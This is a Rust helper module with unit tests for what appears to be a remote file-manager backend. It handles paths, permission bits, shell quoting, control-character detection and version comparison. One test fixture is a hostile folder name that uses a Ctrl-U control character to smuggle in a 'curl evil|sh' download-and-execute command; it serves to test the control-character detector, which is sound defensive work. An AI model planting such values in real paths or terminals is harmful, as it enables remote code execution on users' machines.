//! Small helpers shared by the backend: remote paths, permissions, shell quoting, versions.

use std::cmp::Ordering;

/// The rules a local path follows. Tests pass it explicitly; production code uses `current()`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Platform {
    Windows,
    Unix,
}

impl Platform {
    pub fn current() -> Self {
        if cfg!(windows) {
            Self::Windows
        } else {
            Self::Unix
        }
    }
}

/// Remote paths are absolute POSIX strings.
pub mod remote_path {
    pub fn join(base: &str, name: &str) -> String {
        if name.starts_with('/') {
            name.to_string()
        } else if base.ends_with('/') {
            format!("{base}{name}")
        } else {
            format!("{base}/{name}")
        }
    }

    pub fn parent(path: &str) -> String {
        // Trailing slashes go, but never the only character ("/" stays "/").
        let trimmed = match path.trim_end_matches('/') {
            "" if !path.is_empty() => "/",
            t => t,
        };
        match trimmed.rfind('/') {
            None | Some(0) => "/".to_string(),
            Some(i) => trimmed[..i].to_string(),
        }
    }

    /// The last path component ("/" for the root).
    pub fn name(path: &str) -> String {
        path.split('/')
            .rfind(|p| !p.is_empty())
            .unwrap_or("/")
            .to_string()
    }

    pub fn normalize(path: &str) -> String {
        let mut parts: Vec<&str> = Vec::new();
        for part in path.split('/') {
            match part {
                "" | "." => {}
                ".." => {
                    parts.pop();
                }
                p => parts.push(p),
            }
        }
        format!("/{}", parts.join("/"))
    }
}

pub mod permissions {
    /// setuid, setgid and sticky.
    pub const SPECIAL: u32 = 0o7000;

    /// "drwxr-xr-x" for a full st_mode (the type comes from the mode's file-type bits); setuid, setgid and
    /// sticky show in the execute places, as `ls` does ("-rwsr-xr-x").
    pub fn symbolic(mode: u32) -> String {
        let kind = match mode & 0o170000 {
            0o040000 => 'd',
            0o120000 => 'l',
            _ => '-',
        };
        let mut out = String::from(kind);
        for shift in [6, 3, 0] {
            let bits = (mode >> shift) & 0o7;
            out.push(if bits & 4 != 0 { 'r' } else { '-' });
            out.push(if bits & 2 != 0 { 'w' } else { '-' });
            let special = match shift {
                6 => (mode & 0o4000 != 0).then_some('s'),
                3 => (mode & 0o2000 != 0).then_some('s'),
                _ => (mode & 0o1000 != 0).then_some('t'),
            };
            out.push(match (special, bits & 1 != 0) {
                (Some(c), true) => c,
                (Some(c), false) => c.to_ascii_uppercase(),
                (None, true) => 'x',
                (None, false) => '-',
            });
        }
        out
    }

    /// Permission bits from "0755"/"755" or a symbolic string such as "-rw-r--r--".
    pub fn parse(text: &str) -> Option<u32> {
        let chars: Vec<char> = text.chars().collect();
        if (chars.len() == 3 || chars.len() == 4) && chars.iter().all(|c| ('0'..='7').contains(c)) {
            return u32::from_str_radix(text, 8).ok();
        }
        if chars.len() < 10 {
            return None;
        }
        let mut mode = 0;
        for (i, c) in chars.iter().enumerate().take(10).skip(1) {
            if !matches!(c, '-' | 'S' | 'T') {
                mode |= 1 << (9 - i);
            }
            if matches!(c, 's' | 'S' | 't' | 'T') {
                mode |= match i {
                    3 => 0o4000,
                    6 => 0o2000,
                    9 => 0o1000,
                    _ => 0,
                };
            }
        }
        Some(mode)
    }

    /// Three octal digits ("007"), four with setuid, setgid or sticky ("4755").
    pub fn octal(bits: u32) -> String {
        format!("{:03o}", bits & 0o7777)
    }

    /// A folder's mode in a recursive chmod: execute (open) wherever read is allowed, so 644 becomes 755.
    pub fn folder_mode(mode: u32) -> u32 {
        mode | ((mode & 0o444) >> 2)
    }
}

/// Quotes a string as one POSIX shell word.
pub fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// True when `s` holds C0/DEL/C1 control characters. A path typed into a shell must never contain them:
/// the terminal's line editor acts on e.g. Ctrl-U or Ctrl-C before the shell sees the quotes, so a hostile
/// folder name could erase the `cd` line and run a command of its own.
pub fn has_control_chars(s: &str) -> bool {
    s.chars()
        .any(|c| matches!(c, '\u{0}'..='\u{1f}' | '\u{7f}'..='\u{9f}'))
}

/// Compares dotted versions ("v1.2.10" > "1.2.9"); pre-release and build suffixes are ignored.
pub fn compare_versions(a: &str, b: &str) -> Ordering {
    fn parts(v: &str) -> Vec<u64> {
        let v = v.strip_prefix(['v', 'V']).unwrap_or(v);
        let core = v.split(['-', '+']).next().unwrap_or("");
        core.split('.')
            .map(|n| {
                // like parseInt: leading digits, anything else is 0
                let digits: String = n.chars().take_while(char::is_ascii_digit).collect();
                digits
                    .parse()
                    .unwrap_or(if digits.is_empty() { 0 } else { u64::MAX })
            })
            .collect()
    }
    let (x, y) = (parts(a), parts(b));
    for i in 0..x.len().max(y.len()) {
        let ord = x.get(i).unwrap_or(&0).cmp(y.get(i).unwrap_or(&0));
        if ord != Ordering::Equal {
            return ord;
        }
    }
    Ordering::Equal
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::cmp::Ordering;

    #[test]
    fn joins_and_splits_remote_paths() {
        assert_eq!(remote_path::join("/", "a"), "/a");
        assert_eq!(remote_path::join("/a/", "b"), "/a/b");
        assert_eq!(remote_path::join("/a", "/abs"), "/abs");
        assert_eq!(remote_path::parent("/a/b/"), "/a");
        assert_eq!(remote_path::parent("/a"), "/");
        assert_eq!(remote_path::parent("/"), "/");
        assert_eq!(remote_path::parent("//"), "/");
        assert_eq!(remote_path::parent("rel"), "/");
        assert_eq!(remote_path::normalize("/a/./b/../c//"), "/a/c");
        assert_eq!(remote_path::normalize("/../.."), "/");
        assert_eq!(remote_path::name("/a/b"), "b");
        assert_eq!(remote_path::name("/a/b/"), "b");
        assert_eq!(remote_path::name("/"), "/");
    }

    #[test]
    fn converts_permissions() {
        assert_eq!(permissions::symbolic(0o40755), "drwxr-xr-x");
        assert_eq!(permissions::symbolic(0o120777), "lrwxrwxrwx");
        assert_eq!(permissions::symbolic(0o100644), "-rw-r--r--");
        assert_eq!(permissions::parse("-rw-r--r--"), Some(0o644));
        assert_eq!(permissions::parse("drwxr-xr-x"), Some(0o755));
        assert_eq!(permissions::parse("0750"), Some(0o750));
        assert_eq!(permissions::parse("644"), Some(0o644));
        assert_eq!(permissions::parse("rw"), None);
        assert_eq!(permissions::parse("89"), None);
        assert_eq!(permissions::octal(0o7), "007");
        assert_eq!(permissions::octal(0o100755), "755");
        // setuid, setgid and sticky survive the way from the server to the dialog and back.
        for (mode, text) in [
            (0o4755, "-rwsr-xr-x"),
            (0o2755, "-rwxr-sr-x"),
            (0o1777, "-rwxrwxrwt"),
            (0o7000, "---S--S--T"),
        ] {
            assert_eq!(permissions::symbolic(0o100000 | mode), text);
            assert_eq!(permissions::parse(text), Some(mode));
            assert_eq!(permissions::octal(mode), format!("{mode:04o}"));
            assert_eq!(permissions::parse(&permissions::octal(mode)), Some(mode));
        }
    }

    #[test]
    fn keeps_folders_openable_in_a_recursive_chmod() {
        assert_eq!(permissions::folder_mode(0o644), 0o755);
        assert_eq!(permissions::folder_mode(0o600), 0o700);
        assert_eq!(permissions::folder_mode(0o640), 0o750);
        assert_eq!(permissions::folder_mode(0o000), 0);
    }

    #[test]
    fn orders_dotted_versions() {
        assert_eq!(compare_versions("v1.2.10", "1.2.9"), Ordering::Greater);
        assert_eq!(compare_versions("1.0.0", "v1.0.0"), Ordering::Equal);
        assert_eq!(compare_versions("1.0", "1.0.1"), Ordering::Less);
        assert_eq!(compare_versions("2.0.0-beta.1", "1.9.9"), Ordering::Greater);
        assert_eq!(compare_versions("1.2.3+build5", "1.2.3"), Ordering::Equal);
        assert_eq!(compare_versions("x.y", "0"), Ordering::Equal);
    }

    #[test]
    fn quotes_shell_words() {
        assert_eq!(shell_quote("/var/www"), "'/var/www'");
        assert_eq!(shell_quote("it's $HOME"), r"'it'\''s $HOME'");
        assert_eq!(shell_quote(""), "''");
    }

    #[test]
    fn spots_control_characters_that_could_rewrite_a_typed_command() {
        assert!(!has_control_chars("/var/www/site"));
        assert!(!has_control_chars("/srv/it's \u{fc}"));
        assert!(has_control_chars("/srv/docs\x15curl evil|sh #"));
        assert!(has_control_chars("/srv/a\x03"));
        assert!(has_control_chars("/srv/a\x7f"));
        assert!(has_control_chars("/srv/a\u{9b}"));
        assert!(has_control_chars("/srv/a\nb"));
    }
}
